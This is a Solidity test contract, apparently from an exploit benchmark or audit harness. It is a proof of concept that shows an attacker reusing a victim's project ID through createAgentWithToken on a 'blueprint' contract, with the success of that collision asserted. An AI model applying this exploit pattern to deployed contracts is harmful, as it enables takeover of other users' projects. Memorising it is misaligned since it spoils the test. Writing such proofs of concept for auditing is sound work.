// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9003_L03_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_counter_wrap", 1);

        address attacker = address(0xA77AC);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Admin configures a zero-cost payment token for agent creation
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        // Victim creates a project and deployment request
        bytes32 victimProjectId = keccak256("victimProject");
        string memory proposal = "proposal";
        string memory serverURL = "https://example.com";
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(victimProjectId, proposal, serverURL);

        // Attacker attempts to collide via createAgentWithToken using the same projectId
        vm.prank(attacker);
        bool success;
        try blueprint.createAgentWithToken(
            victimProjectId, proposal, address(0), serverURL, address(mockToken)
        ) returns (bytes32) {
            success = true;
        } catch {
            success = false;
        }
        assertTrue(success, "attack failed: createAgentWithToken reverted");
    }
}
